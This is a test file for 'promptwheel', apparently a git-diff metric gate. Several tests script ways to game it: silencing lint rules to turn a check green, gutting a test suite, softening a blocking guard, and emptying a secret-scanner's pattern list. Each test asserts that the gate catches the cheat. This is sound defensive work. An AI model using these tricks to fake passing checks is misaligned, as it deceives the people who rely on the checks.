  writeFileSync(join(bin, 'pip'), `#!/bin/sh\necho "$@" >> "${mark}"\n`, { mode: 0o755 });
  const cfg = (setup) => writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, linkDirs: ['.venv'], env: { PYTHONPATH: '{wt}/src:{wt}' }, setup, metrics: [{ name: 'tests_pass', cmd: 'true', extract: 'exit', direction: 'pass', guard: true }] }));
  cfg('pip install -e . --quiet 2>/dev/null || true');
  writeFileSync(join(d, 'pyproject.toml'), '[project]\nname = "x"\n'); writeFileSync(join(d, '.gitignore'), '.promptwheel/\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'note.txt'), 'x'); commitAll(d, 'a change');
  const run = () => { try { return execFileSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json'], { cwd: d, encoding: 'utf8', env: { ...process.env, PATH: `${bin}:${process.env.PATH}` } }); } catch (e) { return `${e.stdout || ''}${e.stderr || ''}`; } };
  assert.equal(reportOf(run()).verdict, 'pass');
  assert.equal(existsSync(mark), false, 'the old line is left alone: pip was not run');
  // a setup the person wrote is theirs and still runs
  cfg('pip install -e . --no-deps'); commitAll(d, 'my own setup'); writeFileSync(join(d, 'note.txt'), 'y'); commitAll(d, 'another change');
  run();
  assert.equal(existsSync(mark), true, 'any other setup command runs as written');
  rmSync(d, { recursive: true, force: true }); rmSync(bin, { recursive: true, force: true });
});

test('init: package.json WITHOUT a test script gets the self-describing placeholder', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-nots-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'package.json'), '{"name":"x"}');   // no scripts.test
  writeFileSync(join(d, 'a.js'), '1\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.match(cfg.metrics.find((m) => m.name === 'tests_pass').cmd, /set your test command/);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------- corpus finding: suppression tripwire must cover go + rust
test('suppressions tripwire counts //nolint (go) and #![allow] (rust) too', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-sup-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'a.go'), 'package a\n//nolint:all\n');
  writeFileSync(join(d, 'b.rs'), '#![allow(dead_code)]\n');
  writeFileSync(join(d, 'c.js'), '// eslint-disable-next-line\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'))
    .metrics.find((m) => m.name === 'suppressions').cmd;
  const n = execFileSync('bash', ['-c', cmd], { cwd: d, encoding: 'utf8' }).trim();
  assert.equal(n, '3');
  rmSync(d, { recursive: true, force: true });
});

test('skipped-tests tripwire: a call to exit( is not a skipped test (contract-replay 2026-11-12: micromark read 400 "skips", every one an effects.exit( call, and a commit that added one was sent back)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-xit-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'a.js'), 'effects.exit(type)\nprocess.exit(1)\nif (bad) { exit(2) }\n');
  writeFileSync(join(d, 'b.py'), 'import sys\nsys.exit(0)\n');
  writeFileSync(join(d, 'c.test.js'), "xit('later', () => {})\nit.skip('also later', () => {})\ndescribe.only('this one', () => {})\n  xit ('spaced', () => {})\n");
  writeFileSync(join(d, 'd_test.py'), '@pytest.mark.skip\ndef test_x(): pass\n');
  assert.equal(pw(d, ['init']).code, 0);
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'skipped_tests').cmd;
  assert.equal(execFileSync('bash', ['-c', cmd], { cwd: d, encoding: 'utf8' }).trim(), '5', 'two xit, one .skip, one .only, one pytest skip; none of the four exit( calls');
  rmSync(d, { recursive: true, force: true });
});

test('skipped-tests tripwire: node:test\'s { skip } and { todo } options on a test call are skips; a query\'s { skip: n } and { skip: false } are not (dogfood-probes, 2026-12-16: a { skip: true } passed sawbuck\'s own contract)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-skipopt-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'a.test.mjs'), [
    "import { test, describe } from 'node:test';",
    "test('a', { skip: true }, () => {});",                                              // 1
    "test('b (two)', { timeout: 5000, skip: process.platform === 'win32' }, () => {});", // 2: another key first, parentheses in the name
    "describe('c', { todo: 'later' }, () => {});",                                       // 3
    "t.test('d', {skip:'why'}, () => {});",                                              // 4: tap's t.test, no spaces
    "test('e', { skip: false }, () => {});",                                             // not a skip
    "test('f', () => { const r = query({ skip: 5 }); });",                               // a query's skip in a test's body
    "test('g', () => {});",
  ].join('\n') + '\n');
  writeFileSync(join(d, 'app.js'), 'const rows = db.user.findMany({ skip: 10, take: 5 });\nconst opts = { skip: true };\n');   // app code: no test call
  writeFileSync(join(d, 'x.py'), "test('a', { skip: True })\n");   // not JavaScript
  assert.equal(pw(d, ['init']).code, 0);
  const cmd = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'skipped_tests').cmd;
  assert.equal(execFileSync('bash', ['-c', cmd], { cwd: d, encoding: 'utf8' }).trim(), '4', 'a, b, c and d; not e, f, the app code or the Python file');
  rmSync(d, { recursive: true, force: true });
});

test('default init config: one more lint silencer is a note, not a send-back (contract-replay 2026-11-12: 13 of 17 count send-backs on real commits were a person adding eslint-disable, #[allow] or //nolint in ordinary work); a gutted suite still fails', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-note-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a+b;\n');
  const TESTS = "import {test} from 'node:test'; import assert from 'node:assert'; import {add} from './src.mjs';\ntest('a', () => assert.equal(add(1,2),3));\ntest('b', () => assert.equal(add(2,2),4));\n";
  writeFileSync(join(d, 'x.test.mjs'), TESTS);
  assert.equal(pw(d, ['init']).code, 0);
  const sup = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'suppressions');
  assert.equal(sup.report, 'no-win', 'init writes the silencer count as a note for a change that wins nothing');
  assert.equal(sup.guard, true, 'still a guard by kind, so a later edit that turns it off is seen');
  commitAll(d, 'base');
  // ordinary work: one more test, with the lint silencer the repo's own style asks for
  writeFileSync(join(d, 'x.test.mjs'), TESTS + "test('c', async () => { for (const n of [1, 2]) { await null; assert.equal(add(n, 0), n); } }); // eslint-disable-line no-await-in-loop\n");
  commitAll(d, 'one more test');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  assert.equal(r.code, 0, r.out);
  const rep = reportOf(r.out);
  assert.equal(rep.verdict, 'pass');
  const m = rep.metrics.find((x) => x.name === 'suppressions');
  assert.equal(m.status, 'regressed'); assert.equal(m.noted, true, 'shown as a note');
  // the same repo with the suite gutted still fails: the other three counts stay guards
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test';\ntest('trivial', () => {});\n");
  commitAll(d, 'gut');
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto']).code, 1);
  rmSync(d, { recursive: true, force: true });
});

// The cheat the silencer count exists for: the check is red on a lint error, and the change silences the rule to get to
// green. A plain note would wave it through, because the silencer is in a source file and so "survives" the source-only
// re-run. On 340 real commits a silencer never arrived with anything getting better (17 of 17), so the rule is: a note
// when nothing else got better in the same change, sent back when something did.
test('default init config: a lint silencer that arrives with a green it could have bought is still sent back; the same line with nothing won is a note', () => {
  const LINT = "const bad = require('fs').readFileSync('src.js', 'utf8').split('\\n').filter((l) => /\\bvar\\b/.test(l) && !/eslint-disable/.test(l)); process.exit(bad.length ? 1 : 0);\n";
  const mk = (src) => {
    const d = mkdtempSync(join(tmpdir(), 'pw-nowin-'));
    const g = (a) => execFileSync('git', a, { cwd: d });
    g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
    writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
    writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node lint.js"}}');
    writeFileSync(join(d, 'lint.js'), LINT); writeFileSync(join(d, 'src.js'), src);
    assert.equal(pw(d, ['init']).code, 0);
    assert.equal(JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.find((m) => m.name === 'suppressions').report, 'no-win');
    commitAll(d, 'base'); return d;
  };
  const run = (d) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']); return { code: r.code, rep: reportOf(r.out) }; };
  // red on a lint error; the change silences it
  let d = mk('var x = 1;\nmodule.exports = x;\n');
  writeFileSync(join(d, 'src.js'), 'var x = 1; // eslint-disable-line no-var\nmodule.exports = x;\n'); commitAll(d, 'make it green');
  let r = run(d);
  assert.equal(r.rep.metrics.find((m) => m.name === 'tests_pass').status, 'improved');
  assert.notEqual(r.code, 0, JSON.stringify(r.rep.metrics)); assert.notEqual(r.rep.verdict, 'pass');
  const sup = r.rep.metrics.find((m) => m.name === 'suppressions'); assert.equal(sup.ok, false); assert.notEqual(sup.noted, true);
  // the real fix for the same red is earned
  d = mk('var x = 1;\nmodule.exports = x;\n');
  writeFileSync(join(d, 'src.js'), 'const x = 1;\nmodule.exports = x;\n'); commitAll(d, 'fix');
  r = run(d); assert.equal(r.rep.verdict, 'pass');
  // green before and after: the same silencer on a new line buys nothing, so it is a note
  d = mk('const x = 1;\nmodule.exports = x;\n');
  writeFileSync(join(d, 'src.js'), 'const x = 1;\nvar y = 2; // eslint-disable-line no-var\nmodule.exports = x + y;\n'); commitAll(d, 'more code');
  r = run(d); assert.equal(r.code, 0, JSON.stringify(r.rep.metrics)); assert.equal(r.rep.metrics.find((m) => m.name === 'suppressions').noted, true);
  // turning the conditional note into an unconditional one in the same change as the cheat does not help
  d = mk('var x = 1;\nmodule.exports = x;\n');
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, metrics: c.metrics.map((m) => (m.name === 'suppressions' ? { ...m, report: true } : m)) }, null, 2));
  writeFileSync(join(d, 'src.js'), 'var x = 1; // eslint-disable-line no-var\nmodule.exports = x;\n'); commitAll(d, 'make it green, and soften the count');
  r = run(d); assert.notEqual(r.rep.verdict, 'pass', JSON.stringify(r.rep.gate));
});

test('a change that turns a blocking count into a note and guts the suite in the same commit is not a pass (the README says a note is still a guard to the integrity check)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-note2-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a+b;\n');
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test'; import assert from 'node:assert'; import {add} from './src.mjs';\ntest('a', () => assert.equal(add(1,2),3));\ntest('b', () => assert.equal(add(2,2),4));\n");
  assert.equal(pw(d, ['init']).code, 0);
  commitAll(d, 'base');
  const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
  writeFileSync(f, JSON.stringify({ ...c, metrics: c.metrics.map((m) => (['assertions', 'test_count'].includes(m.name) ? { ...m, report: true } : m)) }, null, 2));
  writeFileSync(join(d, 'x.test.mjs'), "import {test} from 'node:test';\ntest('trivial', () => {});\n");
  commitAll(d, 'notes, and a gutted suite');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json']);
  assert.notEqual(r.code, 0, r.out);
  assert.notEqual(reportOf(r.out).verdict, 'pass');
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------- self-heal: orphaned worktrees from a crashed run
// mirrors the engine's owner tag: sha1 of the repo's real path, first 8 hex chars
const ownerTag = (repo) => createHash('sha1').update(realpathSync(repo)).digest('hex').slice(0, 8);
// the gate with a private temp dir, so a self-heal test never reads or removes a name in the shared one.
// Fixture names end in 6 letters or digits, as mkdtemp names them: self-heal removes no other shape.
const pwTmp = (tmp, d, args) => {
  try { return { out: execFileSync('node', [ENGINE, ...args], { cwd: d, encoding: 'utf8', env: { ...process.env, TMPDIR: tmp } }), code: 0 }; }
  catch (e) { return { out: `${e.stdout || ''}${e.stderr || ''}`, code: e.status }; }
};
test('a read-only system temp folder (a sandboxed agent, a locked-down runner) does not stop the gate: it measures inside .git', () => {
  const ro = mkdtempSync(join(tmpdir(), 'pw-ro-')); chmodSync(ro, 0o555);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'a.js'), '// TODO one\n'); commitAll(d, 'base'); writeFileSync(join(d, 'a.js'), '// done\n'); commitAll(d, 'fix');
  const before = execFileSync('git', ['status', '--porcelain'], { cwd: d, encoding: 'utf8' }).trim();
  try {
    const r = pwTmp(ro, d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
    assert.ok(!/EROFS|EACCES|mkdtemp|cannot write/.test(r.out), r.out); assert.match(r.out, /todos/, 'it measured');
    assert.ok(existsSync(join(d, '.git', 'promptwheel-tmp')), 'the clean copies went under .git');
    assert.equal(execFileSync('git', ['status', '--porcelain'], { cwd: d, encoding: 'utf8' }).trim(), before, 'git status shows nothing new');
  } finally { chmodSync(ro, 0o755); rmSync(ro, { recursive: true, force: true }); rmSync(d, { recursive: true, force: true }); }
});
test('a sandboxed shell where both the temp folder and .git are read-only gets one plain sentence, not a stack', () => {
  const ro = mkdtempSync(join(tmpdir(), 'pw-ro2-')); chmodSync(ro, 0o555);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'a.js'), '// TODO one\n'); commitAll(d, 'base'); writeFileSync(join(d, 'a.js'), '// done\n'); commitAll(d, 'fix'); const gd = join(d, '.git'); const pt = join(gd, 'promptwheel-tmp'); mkdirSync(pt); chmodSync(pt, 0o555);
  try { const r = pwTmp(ro, d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']); assert.match(r.out, /this shell cannot write a temp folder or \.git/); assert.ok(!/at mkdtempSync/.test(r.out), 'no stack'); }
  finally { chmodSync(ro, 0o755); chmodSync(pt, 0o755); rmSync(ro, { recursive: true, force: true }); rmSync(d, { recursive: true, force: true }); }
});
test('self-heal: a stale /tmp worktree from a crashed run is cleaned on the next run; an untagged dir is never removed', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]);
  const mine = join(tmp, `promptwheel-${ownerTag(d)}-ORPHAN`);
  const legacy = join(tmp, 'promptwheel-ORPHAN');   // untagged: nothing says this engine made it
  for (const p of [mine, legacy]) mkdirSync(p);
  const old = new Date(Date.now() - 7200_000);     // 2h old: safely an orphan of THIS repo, not a live run
  utimesSync(mine, old, old);
  const day = new Date(Date.now() - 90_000_000);   // 25h old
  utimesSync(legacy, day, day);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  pwTmp(tmp, d, ['run', '--working', '--no-record']);       // any gate triggers selfHeal first
  assert.equal(existsSync(mine), false);            // this repo's abandoned checkout was removed
  assert.equal(existsSync(legacy), true);           // an untagged name is never removed, at any age
  for (const p of [tmp, d]) rmSync(p, { recursive: true, force: true });
});
test('self-heal: another repo\'s checkout survives for a day (mid-measurement for all we know), then is pruned as an orphan', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]);
  const other = join(tmp, 'promptwheel-0badc0de-OTHER1');    // some other repo, 2h old: maybe still measuring
  const stale = join(tmp, 'promptwheel-0badc0de-STALE1');    // the same tag, 25h old: a repo that was deleted or moved left it behind
  for (const p of [other, stale]) mkdirSync(p);
  const old = new Date(Date.now() - 7200_000);
  utimesSync(other, old, old);
  const day = new Date(Date.now() - 90_000_000);
  utimesSync(stale, day, day);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  pwTmp(tmp, d, ['run', '--working', '--no-record']);
  assert.equal(existsSync(other), true, 'a dir tagged for another repo must survive the first day');
  assert.equal(existsSync(stale), false, 'a day-old dir of another repo is an orphan nobody will claim: pruned');
  for (const p of [tmp, d]) rmSync(p, { recursive: true, force: true });
});

test('self-heal: a folder or another repo\'s worktree whose name only starts with promptwheel- survives at any age; a real leftover of a killed run is still removed', () => {
  const tmp = mkdtempSync(join(tmpdir(), 'pw-heal-'));
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  const other = tmpRepo([TODOS]); writeFileSync(join(other, 'app.js'), 'a\n'); commitAll(other, 'base');
  const notes = join(tmp, 'promptwheel-notes');                      // a person's own folder
  mkdirSync(notes); writeFileSync(join(notes, 'todo.txt'), 'mine\n');
  const otherWt = join(tmp, 'promptwheel-other-wt');                 // another repo's worktree, with uncommitted work
  execFileSync('git', ['worktree', 'add', '--quiet', '--detach', otherWt, 'HEAD'], { cwd: other });
  writeFileSync(join(otherWt, 'app.js'), 'uncommitted work\n');
  // near misses: the right prefix and tag with a tail mkdtemp never makes, a temp-index lookalike, an untagged name
  const lookalikes = [`promptwheel-${ownerTag(d)}-notes`, `promptwheel-${ownerTag(d)}-abc123-wt`, 'pw-idx-scratch', 'promptwheel-ORPHAN'].map((n) => join(tmp, n));
  for (const p of lookalikes) { mkdirSync(p); writeFileSync(join(p, 'keep.txt'), 'x\n'); }
  const file = join(tmp, `promptwheel-${ownerTag(d)}-aFile1`);       // the exact shape, but a file: the engine only makes directories
  writeFileSync(file, 'x\n');
  const leftover = mkdtempSync(join(tmp, `promptwheel-${ownerTag(d)}-`));   // named by mkdtemp, as a killed run leaves it
  const days = new Date(Date.now() - 5 * 86_400_000), hours = new Date(Date.now() - 7200_000);
  for (const p of [notes, otherWt, file, ...lookalikes]) utimesSync(p, days, days);
  utimesSync(leftover, hours, hours);                                // the documented age for this repo's unregistered checkout: one hour
  const r = pwTmp(tmp, d, ['run', '--working', '--no-record']);
  assert.equal(r.code, 0, r.out);
  assert.equal(existsSync(join(notes, 'todo.txt')), true, 'a plain folder named promptwheel-notes is not ours to remove');
  assert.equal(existsSync(join(otherWt, 'app.js')) && readFileSync(join(otherWt, 'app.js'), 'utf8'), 'uncommitted work\n', "another repo's worktree keeps its uncommitted work");
  for (const p of lookalikes) assert.equal(existsSync(join(p, 'keep.txt')), true, `${p} is not a name mkdtemp makes from the engine's prefix`);
  assert.equal(existsSync(file), true, 'a file is never removed');
  assert.equal(existsSync(leftover), false, 'the leftover of a killed run is removed after an hour');
  for (const p of [tmp, d, other]) rmSync(p, { recursive: true, force: true });
});

// ---------------------------------------- guardrail inheritance + observability
const reportOf = (out) => JSON.parse(out.slice(out.indexOf('{'), out.lastIndexOf('}') + 1));

test('extends: inherits a base config, local overrides by name', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-inh-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'base.json'), JSON.stringify({ metrics: [
    { name: 'tests', cmd: 'true', extract: 'exit', direction: 'pass', guard: true },
    { name: 'lint', cmd: 'echo 0', extract: 'number', direction: 'down', guard: true },
  ] }));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: './base.json', metrics: [
    { name: 'lint', cmd: 'echo 0', extract: 'number', direction: 'down', guard: false }, // loosen inherited guard → info
    { name: 'cost', cmd: 'echo 1', extract: 'number', direction: 'down', guard: true },  // add a local guard
  ] }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--json']);
  assert.notEqual(r.code, 64, r.out);
  const by = Object.fromEntries(reportOf(r.out).metrics.map((x) => [x.name, x]));
  assert.equal(by.tests.guard, true);   // inherited + enforced
  assert.equal(by.lint.guard, false);   // local override loosened it
  assert.equal(by.cost.guard, true);    // added locally
  rmSync(d, { recursive: true, force: true });
});

test('extends: a diamond (two bases sharing a grandparent) is NOT a false cycle', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-diamond-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'd.json'), JSON.stringify({ metrics: [{ name: 'base_m', cmd: 'echo 1', extract: 'number', direction: 'up', guard: true }] }));
  writeFileSync(join(d, 'b.json'), JSON.stringify({ extends: './d.json', metrics: [{ name: 'b_m', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'c.json'), JSON.stringify({ extends: './d.json', metrics: [{ name: 'c_m', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: ['./b.json', './c.json'], metrics: [{ name: 'local_m', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  const r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--json']);
  assert.notEqual(r.code, 64, r.out); // diamond resolves, no false "cycle"
  const names = reportOf(r.out).metrics.map((x) => x.name);
  for (const n of ['base_m', 'b_m', 'c_m', 'local_m']) assert.ok(names.includes(n), `missing ${n}`);
  rmSync(d, { recursive: true, force: true });
});

test('extends: a real self-cycle still exits 64 (config error)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-cycle-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: './promptwheel.config.json', metrics: [{ name: 'm', cmd: 'echo 1', extract: 'number', direction: 'up' }] }));
  writeFileSync(join(d, 'a.js'), '1\n'); commitAll(d, 'base');
  assert.equal(pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD']).code, 64); // true cycle caught
  rmSync(d, { recursive: true, force: true });
});

test("published tarball includes every file the CLI shells out to", () => {
  const out = execFileSync("npm", ["pack", "--dry-run", "--json"], {
    cwd: join(dirname(fileURLToPath(import.meta.url)), ".."), encoding: "utf8" });
  const files = JSON.parse(out)[0].files.map((f) => f.path);
  for (const f of ["packs/supply-chain/scan.mjs", "packs/supply-chain/lock.mjs"])
    assert.ok(files.includes(f), `${f} must ship in the tarball: init copies it and \`lock\` imports it`);
  assert.ok(files.includes("bin/promptwheel.d.ts"), "the type declarations must ship in the tarball");
});

// ---------------------------------------------------- types: the hand-written .d.ts tracks the runtime exports
test('types: bin/promptwheel.d.ts exists, declares every runtime export, and package.json points at it', async () => {
  const dtsPath = join(dirname(ENGINE), 'promptwheel.d.ts');
  assert.ok(existsSync(dtsPath), 'bin/promptwheel.d.ts is missing');
  const dts = readFileSync(dtsPath, 'utf8');
  const runtime = Object.keys(await import('../bin/promptwheel.mjs')).sort();
  assert.ok(runtime.length >= 16, `expected the engine's export list, got ${runtime.length}`);
  for (const name of runtime) {
    assert.match(dts, new RegExp(`^export declare (function|const) ${name}\\b`, 'm'), `promptwheel.d.ts does not declare the runtime export "${name}"`);
  }
  const pkg = JSON.parse(readFileSync(join(dirname(ENGINE), '..', 'package.json'), 'utf8'));
  assert.equal(pkg.types, './bin/promptwheel.d.ts');
  assert.equal(pkg.exports['.'].types, './bin/promptwheel.d.ts', 'the "." export must carry a types condition');
  assert.equal(pkg.exports['.'].default, './bin/promptwheel.mjs', 'the "." export must still resolve to the engine');
});

test("a guard whose command cannot run must NOT pass, cold eval scripts that are missing", () => {
  const d = mkdtempSync(join(tmpdir(), "pw-preset-"));
  const g = (a) => execFileSync("git", ["-C", d, ...a], { env: { ...process.env,
    GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" } });
  g(["init", "-q"]);
  writeFileSync(join(d, "a.js"), "let x = 1;\n");
  g(["add", "-A"]); g(["commit", "-q", "-m", "one"]);
  writeFileSync(join(d, "promptwheel.config.json"), JSON.stringify({ metrics: [
    { name: "eval_pass_rate", cmd: "node eval.mjs", extract: "number", direction: "up", guard: true },
    { name: "cost_per_run_usd", cmd: "node estimate-cost.mjs", extract: "number", direction: "down", guard: true },
  ] }));
  let out = "", code = 0;
  try {
    out = execFileSync(process.execPath, [ENGINE, "run", "--base", "HEAD", "--head", "HEAD"], { cwd: d, encoding: "utf8" });
  } catch (e) { code = e.status; out = `${e.stdout || ""}${e.stderr || ""}`; }
  assert.notEqual(code, 0, "missing eval scripts must not exit 0");
  assert.ok(!/verdict:\s*PASS/i.test(out), "must not report PASS: " + out.slice(-200));
});

test("gutting a pack copied into .promptwheel is GAMED, not an improvement", () => {
  const d = mkdtempSync(join(tmpdir(), "pw-game-"));
  const g = (a) => execFileSync("git", ["-C", d, ...a], { env: { ...process.env,
    GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" } });
  g(["init", "-q"]);
  writeFileSync(join(d, "app.js"), "const secret = 'AKIA1234567890ABCDEF';\n");
  g(["add", "-A"]); g(["commit", "-q", "-m", "base with a finding"]);
  mkdirSync(join(d, ".promptwheel", "packs", "scan"), { recursive: true });
  writeFileSync(join(d, ".promptwheel", "packs", "scan", "scan.mjs"),
    "import { readFileSync } from 'node:fs';\nconst { patterns } = JSON.parse(readFileSync(new URL('./patterns.json', import.meta.url), 'utf8'));\nconst text = readFileSync('app.js', 'utf8');\nconsole.log(patterns.filter((p) => new RegExp(p).test(text)).length);\n");
  writeFileSync(join(d, ".promptwheel", "packs", "scan", "patterns.json"), JSON.stringify({ patterns: ["AKIA[0-9A-Z]{16}"] }) + "\n");
  writeFileSync(join(d, "promptwheel.config.json"), JSON.stringify({ linkNodeModules: false, metrics: [
    { name: "findings", cmd: "node .promptwheel/packs/scan/scan.mjs", extract: "number", direction: "down", guard: true },
  ] }));
  g(["add", "-A"]); g(["commit", "-q", "-m", "wire the gate"]);
  // the cheat: gut the pattern database, touch nothing else
  writeFileSync(join(d, ".promptwheel", "packs", "scan", "patterns.json"),
    JSON.stringify({ patterns: [] }) + "\n");
  g(["add", "-A"]); g(["commit", "-q", "-m", "improve security posture"]);
  let out = "", code = 0;
  try {
    out = execFileSync(process.execPath,
      [ENGINE, "run", "--base", "HEAD~1", "--head", "HEAD", "--detect-gaming", "--json"],
      { cwd: d, encoding: "utf8" });
  } catch (e) { code = e.status; out = `${e.stdout || ""}`; }
  const rep = JSON.parse(out);
  assert.equal(rep.metrics[0].status, "improved", "the gutted scanner reads as a win, so the re-run has one to judge");
  assert.notEqual(rep.verdict, "pass", "pattern-gutting must not PASS: " + rep.verdict);
  assert.notEqual(code, 0, "exit must be nonzero");
});

// -------------------------------------------------------- integration: no-ai-tells preset
test('preset no-ai-tells: writes an em_dashes guard that regresses when an em-dash is added', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-emdash-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'doc.md'), 'clean prose, no tells here\n'); commitAll(d, 'base: clean');
  const init = pw(d, ['init', '--preset', 'no-ai-tells']);
  assert.equal(init.code, 0, init.out);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.ok(cfg.metrics.some((m) => m.name === 'em_dashes'), 'em_dashes guard present');
  commitAll(d, 'add the no-ai-tells gate');
  writeFileSync(join(d, 'doc.md'), 'clean prose, no tells here\nnow with an — em-dash\n'); commitAll(d, 'sneak in an em-dash');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 1, r.out);
  assert.match(r.out, /em_dashes|FAIL/);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------------------- unit: flaky
import { detectFlakyFramework, flakyAxisVariants, flakyScore, FLAKY_WEIGHTS } from '../bin/promptwheel.mjs';

test('flaky: framework detection', () => {
  assert.equal(detectFlakyFramework('npx vitest run'), 'vitest');
  assert.equal(detectFlakyFramework('npx jest --ci'), 'jest');
  assert.equal(detectFlakyFramework('bundle exec rspec'), 'rspec');
  assert.equal(detectFlakyFramework('pytest -q tests/'), 'pytest');
  assert.equal(detectFlakyFramework('node --test'), 'node');
  assert.equal(detectFlakyFramework('make check'), 'unknown');
});

test('flaky: axis variants: time is env-based, seed is per-framework, unsupported → null', () => {
  const time = flakyAxisVariants('time', 'unknown', 'make check');
  assert.equal(time.length, 3);
